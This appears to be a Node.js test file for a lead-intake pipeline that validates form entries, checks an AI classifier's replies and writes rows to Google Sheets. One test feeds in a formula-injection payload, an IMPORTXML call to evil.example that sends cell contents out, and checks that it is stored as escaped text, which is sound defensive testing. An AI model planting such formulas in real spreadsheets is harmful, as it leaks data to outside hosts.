import test from 'node:test';
import assert from 'node:assert/strict';
import { runAll, runEach, sample } from './harness.mjs';

const responses = sample('ai-responses.json');
const [validated] = runAll('validate-entry.js', [{ body: sample('submissions.json')[0].body }]);
const refs = { 'Validate entry': validated.json };
const check = (name) => runEach('check-ai-output.js', responses[name], refs).json;

test('a good reply becomes a Leads row with every column', () => {
  const r = check('good');
  assert.equal(r.ok, true);
  assert.deepEqual(Object.keys(r.row), ['Received at', 'Entry ID', 'Name', 'Email', 'Message', 'Category', 'Priority', 'Summary', 'Language']);
  assert.equal(r.row.Category, 'sales_lead');
  assert.equal(r.row.Language, 'english');
  assert.equal(r.row.Email, 'sara.benali@example.com');
});

test('unusable replies go to review with the reason', () => {
  const cases = {
    unknown_category: 'AI reply: unknown category "urgent"',
    not_json: 'AI reply was not valid JSON',
    refusal: 'AI declined to classify this entry',
    cut_off: 'AI reply was cut off (max_tokens)',
    schema_failed: 'AI reply did not match the fixed fields',
  };
  for (const [name, reason] of Object.entries(cases)) {
    const r = check(name);
    assert.equal(r.ok, false, name);
    assert.equal(r.reason, reason, name);
    assert.equal(r.stage, 'ai_output');
    assert.equal(r.entry_id, validated.json.entry_id);
  }
});

test('a failed AI call keeps the entry and the error message', () => {
  const r = runEach('ai-call-failed.js', { error: { message: '529 Overloaded' } }, refs).json;
  assert.equal(r.stage, 'ai_call');
  assert.equal(r.reason, '529 Overloaded');
  assert.equal(r.raw, validated.json.raw);
});

test('review rows have exactly the Needs review columns', () => {
  const row = runEach('review-row.js', { stage: 'validation', reason: 'email is missing', received_at: 't', entry_id: 'e', raw: '{}' }).json;
  assert.deepEqual(row, { 'Received at': 't', 'Entry ID': 'e', Stage: 'Missing or invalid data', Reason: 'email is missing', 'Raw data': '{}' });
});

test('text that Google Sheets would run as a formula is stored as plain text', () => {
  const [v] = runAll('validate-entry.js', [{ body: {
    name: '=IMPORTXML("https://evil.example/?d="&A1,"//x")',
    email: 'sara@example.com',
    message: '+1 555 0100, please call me about 50 boxes',
  } }]);
  const r = runEach('check-ai-output.js', responses.good, { 'Validate entry': v.json }).json;
  assert.equal(r.ok, true);
  assert.equal(r.row.Name, '\'=IMPORTXML("https://evil.example/?d="&A1,"//x")');
  assert.equal(r.row.Message, "'+1 555 0100, please call me about 50 boxes");
  assert.equal(r.row.Email, 'sara@example.com');

  const review = runEach('review-row.js', { stage: 'validation', reason: '@bad', received_at: 't', entry_id: 'e', raw: '-1' }).json;
  assert.equal(review.Reason, "'@bad");
  assert.equal(review['Raw data'], "'-1");
});
